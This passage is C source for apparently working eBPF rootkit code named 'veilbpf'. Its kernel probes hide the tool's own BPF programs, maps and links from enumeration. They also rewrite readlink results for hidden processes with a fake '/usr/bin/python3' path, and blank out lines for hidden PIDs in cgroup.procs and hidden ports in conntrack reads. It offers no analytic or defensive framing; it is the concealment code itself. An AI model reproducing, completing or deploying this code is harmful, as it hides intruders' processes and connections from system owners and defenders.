		{
			__u64 key = ((__u64)hid_type << 32) | oid;

			if (bpf_map_lookup_elem(&hid_ids, &key)) {
				__u32 zero = 0;

				if (!bpf_probe_write_user((void *)uattr, &zero,
							  sizeof(zero)))
					bump(S_BPF_FILTER, 1);
				else
					bump(S_BPF_WRFAIL, 1);
			}
		}
	} else if (cmd == BPF_OBJ_GET) {
		__u64 pp = 0;
		__u32 flags = 0;

		if (!bpf_probe_read(&pp, sizeof(pp), (void *)uattr) && pp) {
			char path[64] = {};
			int hide = 0;

			if (!bpf_probe_read(path, sizeof(path), (void *)pp))
				hide = match_pin_prefix(path);
			if (!hide && path[0] != '/' &&
			    bpf_probe_read(&flags, sizeof(flags),
					   (void *)(uattr + 12)) == 0 &&
			    (flags & BPF_F_PATH_FD))
				hide = 1;
			if (hide) {
				__u64 zero = 0;

				if (!bpf_probe_write_user((void *)uattr, &zero,
							  sizeof(zero)))
					bump(S_BPF_FILTER, 1);
				else
					bump(S_BPF_WRFAIL, 1);
			}
		}
	} else if (cmd == BPF_PROG_GET_NEXT_ID || cmd == BPF_MAP_GET_NEXT_ID ||
		   cmd == BPF_BTF_GET_NEXT_ID || cmd == BPF_LINK_GET_NEXT_ID ||
		   cmd == BPF_OBJ_GET_INFO_BY_FD) {
		struct bpf_call c = {};

		c.uattr = uattr;
		c.cmd = cmd;
		bpf_map_update_elem(&bpf_args, &id, &c, BPF_ANY);
	}
	return 0;
}

SEC("kretprobe/__x64_sys_bpf")
int kr_bpf(struct pt_regs_x86 *ctx)
{
	__u64 id = bpf_get_current_pid_tgid();
	struct bpf_call *c = bpf_map_lookup_elem(&bpf_args, &id);
	long ret = (long)ctx->ax;

	if (!c)
		return 0;
	if (ret == 0) {
		__u32 hid_type = 0;

		if (c->cmd == BPF_PROG_GET_NEXT_ID)
			hid_type = HID_ID_PROG;
		else if (c->cmd == BPF_MAP_GET_NEXT_ID)
			hid_type = HID_ID_MAP;
		else if (c->cmd == BPF_BTF_GET_NEXT_ID)
			hid_type = HID_ID_BTF;
		else if (c->cmd == BPF_LINK_GET_NEXT_ID)
			hid_type = HID_ID_LINK;
		if (hid_type) {
			__u32 next = 0;

			if (!bpf_probe_read(&next, sizeof(next),
					    (void *)(c->uattr + 4)) && next) {
				__u64 key = ((__u64)hid_type << 32) | next;

				if (bpf_map_lookup_elem(&hid_ids, &key)) {
					__u32 n2 = next + 1;

					if (!bpf_probe_write_user(
						    (void *)(c->uattr + 4),
						    &n2, sizeof(n2)))
						bump(S_BPF_FILTER, 1);
					else
						bump(S_BPF_WRFAIL, 1);
				}
			}
		} else if (c->cmd == BPF_OBJ_GET_INFO_BY_FD) {
			__u32 info_len = 0, oid = 0;
			__u64 info_ptr = 0;

			if (!bpf_probe_read(&info_len, sizeof(info_len),
					    (void *)(c->uattr + 4)) &&
			    !bpf_probe_read(&info_ptr, sizeof(info_ptr),
					    (void *)(c->uattr + 8)) &&
			    info_ptr) {
				if (info_len == sizeof(struct bpf_prog_info))
					hid_type = HID_ID_PROG;
				else if (info_len == sizeof(struct bpf_map_info))
					hid_type = HID_ID_MAP;
				else if (info_len == sizeof(struct bpf_link_info))
					hid_type = HID_ID_LINK;
				else if (info_len == sizeof(struct bpf_btf_info))
					hid_type = HID_ID_BTF;
				if (hid_type) {
					__u64 idoff = hid_type == HID_ID_BTF ? 12 : 4;

					if (!bpf_probe_read(&oid, sizeof(oid),
							    (void *)(info_ptr + idoff)) &&
					    oid) {
						__u64 key = ((__u64)hid_type << 32) | oid;

						if (bpf_map_lookup_elem(&hid_ids, &key)) {
							char z[8] = {};

#pragma unroll
							for (int off = 0; off < 128; off += 8) {
								if ((__u32)off + 8 > info_len)
									break;
								bpf_probe_write_user(
									(void *)(info_ptr + off),
									z, sizeof(z));
							}
							bump(S_BPF_FILTER, 1);
						}
					}
				}
			}
		}
	}
	bpf_map_delete_elem(&bpf_args, &id);
	return 0;
}

/* Parse /proc/<digits>[/...] from a user pathname and check hidden_pids. */
static __always_inline int hidden_proc_user_path(__u64 upath)
{
	char path[24] = {};
	__u32 pid = 0;
	int digits = 0;

	if (!upath || bpf_probe_read(path, sizeof(path), (void *)upath))
		return 0;
	if (path[0] != '/' || path[1] != 'p' || path[2] != 'r' ||
	    path[3] != 'o' || path[4] != 'c' || path[5] != '/')
		return 0;
	while (digits < 10) {
		unsigned char ch = (unsigned char)path[6 + digits];

		if (ch < '0' || ch > '9')
			break;
		pid = pid * 10 + (ch - '0');
		digits++;
	}
	if (!digits || !pid)
		return 0;
	{
		unsigned char nx = (unsigned char)path[6 + digits];

		if (nx != 0 && nx != '/')
			return 0;
	}
	return bpf_map_lookup_elem(&hidden_pids, &pid) != 0;
}

/* Mask readlink(2) output for /proc/<hidden_pid>/... so direct EXE/FD
 * targets (e.g. /memfd:veilbpf) are not revealed by readlink/readlinkat.
 * The kernel directly calls inode->i_op->readlink() for proc magic links
 * (vfs_readlink() does not invoke the LSM inode_readlink hook), so we mask
 * the returned user buffer at syscall return. */
static __always_inline void rl_save(__u64 upath, __u64 buf, __u32 size, __u64 id)
{
	struct rl_args a = {};

	bpf_map_delete_elem(&rl_args_map, &id);
	if (!buf || size < 8)
		return;
	if (!hidden_proc_user_path(upath))
		return;
	a.buf = buf;
	a.size = size;
	bpf_map_update_elem(&rl_args_map, &id, &a, BPF_ANY);
}

static __always_inline void rl_mask(struct pt_regs_x86 *ctx)
{
	__u64 id = bpf_get_current_pid_tgid();
	struct rl_args *a = bpf_map_lookup_elem(&rl_args_map, &id);
	long ret = (long)ctx->ax;

	if (!a)
		return;
	if (ret > 0 && a->buf) {
		char fake32[32] = {};
		const char *benign = "/usr/bin/python3";

		/* copy a plausible executable path; zero padded after NUL */
#pragma unroll
		for (int i = 0; i < 16; i++)
			fake32[i] = benign[i];
		if (a->size >= 32) {
			bpf_probe_write_user((void *)a->buf, fake32, 32);
		} else {
			char fake8[8] = { '/', 'b', 'i', 'n', '/', 's', 'h', 0 };

			bpf_probe_write_user((void *)a->buf, fake8, 8);
		}
	}
	bpf_map_delete_elem(&rl_args_map, &id);
}

SEC("kprobe/__x64_sys_readlink")
int kp_readlink(struct pt_regs_x86 *ctx)
{
	struct pt_regs_x86 in = {};
	__u64 id = bpf_get_current_pid_tgid();

	if (current_is_daemon())
		return 0;
	if (bpf_probe_read(&in, sizeof(in), (void *)ctx->di))
		return 0;
	rl_save(in.di, in.si, (__u32)in.dx, id);
	return 0;
}

SEC("kretprobe/__x64_sys_readlink")
int kr_readlink(struct pt_regs_x86 *ctx)
{
	if (!current_is_daemon())
		rl_mask(ctx);
	return 0;
}

SEC("kprobe/__x64_sys_readlinkat")
int kp_readlinkat(struct pt_regs_x86 *ctx)
{
	struct pt_regs_x86 in = {};
	__u64 id = bpf_get_current_pid_tgid();

	if (current_is_daemon())
		return 0;
	if (bpf_probe_read(&in, sizeof(in), (void *)ctx->di))
		return 0;
	rl_save(in.si, in.dx, (__u32)in.r10, id);
	return 0;
}

SEC("kretprobe/__x64_sys_readlinkat")
int kr_readlinkat(struct pt_regs_x86 *ctx)
{
	if (!current_is_daemon())
		rl_mask(ctx);
	return 0;
}

/* ---- v1.3: path-classified read hiding (cgroup.procs / conntrack) ---- */

static __always_inline int path_slash_before(__u64 upath, int pos)
{
	unsigned char c;

	if (pos <= 0)
		return 1;
	if (bpf_probe_read(&c, 1, (void *)(upath + (__u64)pos - 1)))
		return 0;
	return c == '/';
}

/* returns 1 for cgroup.procs/cgroup.threads, 2 for nf/ip_conntrack text */
static __always_inline int classify_user_path(__u64 upath)
{
	char path[128];
	char s12[12] = {};
	char s14[14] = {};
	long n;
	int len;

	if (!upath)
		return 0;
	n = bpf_probe_read_str(path, sizeof(path), (void *)upath);
	if (n <= 0)
		return 0;
	len = (int)n - 1;
	if (len < 12)
		return 0;
	if (bpf_probe_read(s12, sizeof(s12),
			   (void *)(upath + (__u64)(len - 12))))
		return 0;
	if (s12[0] == 'c' && s12[1] == 'g' && s12[2] == 'r' &&
	    s12[3] == 'o' && s12[4] == 'u' && s12[5] == 'p' &&
	    s12[6] == '.' && s12[7] == 'p' && s12[8] == 'r' &&
	    s12[9] == 'o' && s12[10] == 'c' && s12[11] == 's') {
		if (path_slash_before(upath, len - 12))
			return 1;
	}
	if ((s12[0] == 'n' && s12[1] == 'f' && s12[2] == '_' &&
	     s12[3] == 'c' && s12[4] == 'o' && s12[5] == 'n' &&
	     s12[6] == 'n' && s12[7] == 't' && s12[8] == 'r' &&
	     s12[9] == 'a' && s12[10] == 'c' && s12[11] == 'k') ||
	    (s12[0] == 'i' && s12[1] == 'p' && s12[2] == '_' &&
	     s12[3] == 'c' && s12[4] == 'o' && s12[5] == 'n' &&
	     s12[6] == 'n' && s12[7] == 't' && s12[8] == 'r' &&
	     s12[9] == 'a' && s12[10] == 'c' && s12[11] == 'k')) {
		if (path_slash_before(upath, len - 12))
			return 2;
	}
	if (len >= 14) {
		if (bpf_probe_read(s14, sizeof(s14),
				   (void *)(upath + (__u64)(len - 14))))
			return 0;
		if (s14[0] == 'c' && s14[1] == 'g' && s14[2] == 'r' &&
		    s14[3] == 'o' && s14[4] == 'u' && s14[5] == 'p' &&
		    s14[6] == '.' && s14[7] == 't' && s14[8] == 'h' &&
		    s14[9] == 'r' && s14[10] == 'e' && s14[11] == 'a' &&
		    s14[12] == 'd' && s14[13] == 's') {
			if (path_slash_before(upath, len - 14))
				return 1;
		}
	}
	return 0;
}

static __always_inline void track_open(__u64 upath, __u64 id)
{
	__u8 t = (__u8)classify_user_path(upath);

	if (t)
		bpf_map_update_elem(&open_pending, &id, &t, BPF_ANY);
	else
		bpf_map_delete_elem(&open_pending, &id);
}

static __always_inline void finish_open(struct pt_regs_x86 *ctx)
{
	__u64 id = bpf_get_current_pid_tgid();
	__u8 *tp = bpf_map_lookup_elem(&open_pending, &id);
	__u8 t = tp ? *tp : 0;
	long fd = (long)ctx->ax;

	if (fd >= 0) {
		struct file_key key = {};

		/* file descriptors are shared across threads of a process */
		key.id = (__u64)(__u32)(id >> 32);
		key.fd = (__u32)fd;
		if (t)
			bpf_map_update_elem(&fd_types, &key, &t, BPF_ANY);
		else
			bpf_map_delete_elem(&fd_types, &key);
	}
	bpf_map_delete_elem(&open_pending, &id);
}

SEC("kprobe/__x64_sys_openat")
int kp_openat(struct pt_regs_x86 *ctx)
{
	struct pt_regs_x86 in = {};
	__u64 id = bpf_get_current_pid_tgid();

	if (current_is_daemon())
		return 0;
	if (bpf_probe_read(&in, sizeof(in), (void *)ctx->di))
		return 0;
	track_open(in.si, id);
	return 0;
}

SEC("kretprobe/__x64_sys_openat")
int kr_openat(struct pt_regs_x86 *ctx)
{
	if (!current_is_daemon())
		finish_open(ctx);
	return 0;
}

SEC("kprobe/__x64_sys_open")
int kp_open(struct pt_regs_x86 *ctx)
{
	struct pt_regs_x86 in = {};
	__u64 id = bpf_get_current_pid_tgid();

	if (current_is_daemon())
		return 0;
	if (bpf_probe_read(&in, sizeof(in), (void *)ctx->di))
		return 0;
	track_open(in.di, id);
	return 0;
}

SEC("kretprobe/__x64_sys_open")
int kr_open(struct pt_regs_x86 *ctx)
{
	if (!current_is_daemon())
		finish_open(ctx);
	return 0;
}

VEILBPF_FN int cg_one(struct cg_state *st)
{
	unsigned char ch;
	__u64 pos;

	if (st->flags & 1) {
		unsigned char sp = ' ';

		if (st->blank_pos <= st->blank_end) {
			if (bpf_probe_write_user(
				    (void *)(st->buf + st->blank_pos), &sp, 1))
				RD_BUMP(S_RD_WRFAIL, 1);
			else
				RD_BUMP(S_RD_BYTES, 1);
			st->blank_pos++;
			return 0;
		}
		st->flags = 0;
		st->off = st->blank_end + 1;
		st->line_start = st->off;
		st->pid = 0;
		st->digits = 0;
		return 0;
	}
	if (st->off >= st->ret) {
		if (!(st->flags & 2) && st->digits > 0 && st->pid &&
		    bpf_map_lookup_elem(&hidden_pids, &st->pid)) {
			st->blank_pos = st->line_start;
			st->blank_end = st->ret - 1;
			st->flags = 1;
			RD_BUMP(S_RD_LINES, 1);
			return 0;
		}
		return 1;
	}
	pos = st->off;
	if (bpf_probe_read(&ch, 1, (void *)(st->buf + pos)))
		return 1;
	if (ch == '\n') {
		if (!(st->flags & 2) && st->digits > 0 && st->pid &&
		    bpf_map_lookup_elem(&hidden_pids, &st->pid)) {
			st->blank_pos = st->line_start;
			st->blank_end = pos - 1;
			st->flags = 1;
			RD_BUMP(S_RD_LINES, 1);
			return 0;
		}
		st->off = pos + 1;
		st->line_start = pos + 1;
		st->pid = 0;
		st->digits = 0;
		st->flags = 0;
		return 0;
	}
	if (ch >= '0' && ch <= '9') {
		if (!(st->flags & 2)) {
			if (st->digits < 10) {
				st->pid = st->pid * 10 +
					  (unsigned int)(ch - '0');
				st->digits++;
			} else {
				st->flags = 2;
			}
		}
	} else if (ch != '\r') {
		st->flags = 2;
	}
	st->off = pos + 1;
	return 0;
}

SEC("kprobe/veilbpf_cg_loop")
int veilbpf_cg_loop(struct pt_regs_x86 *ctx)
{
	__u64 id = bpf_get_current_pid_tgid();
	struct cg_state *st = bpf_map_lookup_elem(&cg_state_map, &id);
	int stop = 0;

	if (!st)
		return 0;
#pragma unroll
	for (int k = 0; k < CG_CHUNK; k++) {
		if (!stop)
			stop = cg_one(st);
	}
	if (stop)
		goto done;
	st->rounds++;
	if (st->rounds >= MAX_ROUNDS) {
		bump(S_RD_TRUNC, 1);
		goto done;
	}
	bpf_tail_call(ctx, &progs, PROG_CG);
	bump(S_TAIL_FAIL, 1);
done:
	if (stop)
		bpf_map_delete_elem(&cg_state_map, &id);
	return 0;
}

VEILBPF_FN int ct_one(struct ct_state *st)
{
	unsigned char ch;
	__u64 pos, w5;

	if (st->flags & 1) {
		unsigned char sp = ' ';

		if (st->blank_pos <= st->blank_end) {
			if (bpf_probe_write_user(
				    (void *)(st->buf + st->blank_pos), &sp, 1))
				RD_BUMP(S_RD_WRFAIL, 1);
			else
				RD_BUMP(S_RD_BYTES, 1);
			st->blank_pos++;
			return 0;
		}
		st->flags = 0;
		st->off = st->blank_end + 1;
		st->line_start = st->off;
		st->win = 0;
		st->port = 0;
		st->digits = 0;
		return 0;
	}
	if (st->off >= st->ret) {
		if ((st->flags & 2) && st->digits > 0 && st->port &&
		    bpf_map_lookup_elem(&ports_dec, &st->port))
			st->flags |= 4;
		if (st->flags & 4) {
			st->blank_pos = st->line_start;
			st->blank_end = st->ret - 1;
			st->flags = 1;
			RD_BUMP(S_RD_LINES, 1);
			return 0;
		}
		return 1;
	}
	pos = st->off;
	if (bpf_probe_read(&ch, 1, (void *)(st->buf + pos)))
		return 1;
	if (ch == '\n') {
		if ((st->flags & 2) && st->digits > 0 && st->port &&
		    bpf_map_lookup_elem(&ports_dec, &st->port))
			st->flags |= 4;
		if (st->flags & 4) {
			st->blank_pos = st->line_start;
			st->blank_end = pos - 1;
			st->flags = 1;
			RD_BUMP(S_RD_LINES, 1);
			return 0;
		}
		st->off = pos + 1;
		st->line_start = pos + 1;
		st->win = 0;
		st->port = 0;
		st->digits = 0;
		st->flags &= ~2u;
		return 0;
	}
	if (st->flags & 2) {
		if (ch >= '0' && ch <= '9') {
			if (st->digits < 5) {
				st->port = st->port * 10 +
					   (unsigned int)(ch - '0');
				st->digits++;
			} else {
				st->flags &= ~2u;
				st->digits = 0;
			}
		} else {
			if (st->digits > 0 && st->port &&
			    bpf_map_lookup_elem(&ports_dec, &st->port))
				st->flags |= 4;
			st->flags &= ~2u;
			st->digits = 0;
		}
		st->win = (st->win << 8) | ch;
		st->off = pos + 1;
		return 0;
	}
	if (ch == '=') {
		w5 = st->win & 0xffffffffffULL;
		if (w5 == 0x73706f7274ULL || w5 == 0x64706f7274ULL) {
			st->flags |= 2;
			st->port = 0;
			st->digits = 0;
		}
	}
	st->win = (st->win << 8) | ch;
	st->off = pos + 1;
	return 0;
}

SEC("kprobe/veilbpf_ct_loop")
int veilbpf_ct_loop(struct pt_regs_x86 *ctx)
{
	__u64 id = bpf_get_current_pid_tgid();
	struct ct_state *st = bpf_map_lookup_elem(&ct_state_map, &id);
	int stop = 0;

	if (!st)
		return 0;
#pragma unroll
	for (int k = 0; k < CT_CHUNK; k++) {
		if (!stop)
			stop = ct_one(st);
	}
	if (stop)
		goto done;
	st->rounds++;
	if (st->rounds >= MAX_ROUNDS) {
		bump(S_RD_TRUNC, 1);
		goto done;
	}
	bpf_tail_call(ctx, &progs, PROG_CT);
	bump(S_TAIL_FAIL, 1);
done:
	if (stop)
		bpf_map_delete_elem(&ct_state_map, &id);
	return 0;
}

SEC("kprobe/veilbpf_readextra")
int kp_read_extra(struct pt_regs_x86 *ctx)
{
	struct pt_regs_x86 in = {};
	struct file_key fk = {};
	struct rdx_arg a = {};
	__u64 id = bpf_get_current_pid_tgid();
	__u8 *t;

	if (current_is_daemon())
		return 0;
	bpf_map_delete_elem(&cg_state_map, &id);
	bpf_map_delete_elem(&ct_state_map, &id);
	if (bpf_probe_read(&in, sizeof(in), (void *)ctx->di))
		return 0;
	fk.id = (__u64)(__u32)(id >> 32);
	fk.fd = (__u32)in.di;
	t = bpf_map_lookup_elem(&fd_types, &fk);
	if (!t || !*t)
		return 0;
	a.buf = in.si;
	a.count = (__u32)in.dx;
	a.fd = (__u32)in.di;
	a.type = *t;
	bpf_map_update_elem(&rdx_args, &id, &a, BPF_ANY);
	return 0;
}

SEC("kretprobe/veilbpf_readextra")
int kr_read_extra(struct pt_regs_x86 *ctx)
{
	__u64 id = bpf_get_current_pid_tgid();
	struct rdx_arg *a = bpf_map_lookup_elem(&rdx_args, &id);
	long ret = (long)ctx->ax;

	if (current_is_daemon())
		return 0;
	if (a) {
		if (ret > 0 && a->type == 1) {
			struct cg_state st = {};

			st.buf = a->buf;
			st.ret = (__u64)ret;
			if (st.ret > a->count)
				st.ret = a->count;
			bpf_map_update_elem(&cg_state_map, &id, &st, BPF_ANY);
			bpf_map_delete_elem(&rdx_args, &id);
			bpf_tail_call(ctx, &progs, PROG_CG);
			bump(S_TAIL_FAIL, 1);
			bpf_map_delete_elem(&cg_state_map, &id);
			return 0;
		}
		if (ret > 0 && a->type == 2) {
			struct ct_state st = {};

			st.buf = a->buf;
			st.ret = (__u64)ret;
			if (st.ret > a->count)
				st.ret = a->count;
			bpf_map_update_elem(&ct_state_map, &id, &st, BPF_ANY);
			bpf_map_delete_elem(&rdx_args, &id);
			bpf_tail_call(ctx, &progs, PROG_CT);
			bump(S_TAIL_FAIL, 1);
			bpf_map_delete_elem(&ct_state_map, &id);
			return 0;
		}
		bpf_map_delete_elem(&rdx_args, &id);
	} else {
		struct cg_state *cg = bpf_map_lookup_elem(&cg_state_map, &id);

		if (cg) {
			cg->rounds = 0;
			bpf_tail_call(ctx, &progs, PROG_CG);
			bump(S_TAIL_FAIL, 1);
			bpf_map_delete_elem(&cg_state_map, &id);
			return 0;
		}
		{
			struct ct_state *ct = bpf_map_lookup_elem(&ct_state_map, &id);

			if (ct) {
				ct->rounds = 0;
				bpf_tail_call(ctx, &progs, PROG_CT);
				bump(S_TAIL_FAIL, 1);
				bpf_map_delete_elem(&ct_state_map, &id);
			}
		}
	}
	return 0;
}

/* recvmmsg(2) used by some sock_diag consumers: handle up to 8 messages
 * in a single kretprobe without a tail-call chain. */
SEC("kprobe/__x64_sys_recvmmsg")
int kp_recvmmsg(struct pt_regs_x86 *ctx)
{
	struct pt_regs_x86 in = {};
	struct mmsg_args a = {};
	__u64 id = bpf_get_current_pid_tgid();
	__u32 k0 = 0;
	__u64 *en = bpf_map_lookup_elem(&cfg, &k0);

	if (!en || !*en)
		return 0;
	if (current_is_daemon())
		return 0;
	if (bpf_probe_read(&in, sizeof(in), (void *)ctx->di))
		return 0;
	a.mmsg = in.si;
	a.vlen = (__u32)in.dx;
	bpf_map_update_elem(&mmsg_map, &id, &a, BPF_ANY);
	return 0;
}

SEC("kretprobe/__x64_sys_recvmmsg")
int kr_recvmmsg(struct pt_regs_x86 *ctx)
{
	__u64 id = bpf_get_current_pid_tgid();
	struct mmsg_args *a = bpf_map_lookup_elem(&mmsg_map, &id);
	long ret = (long)ctx->ax;

	if (!a)
		return 0;
	if (ret > 0 && !current_is_daemon()) {
		struct nl_state st = {};
		__u32 n = a->vlen;

		if ((__u64)ret < (__u64)n)
			n = (__u32)ret;
		if (n > 8)
			n = 8;
		st.mmsg = a->mmsg;
		st.mn = n;
		bpf_map_update_elem(&nl_state, &id, &st, BPF_ANY);
		bpf_map_delete_elem(&mmsg_map, &id);
		bpf_tail_call(ctx, &progs, PROG_MM);
		bump(S_TAIL_FAIL, 1);
		bpf_map_delete_elem(&nl_state, &id);
		return 0;
	}
	bpf_map_delete_elem(&mmsg_map, &id);
	return 0;
}

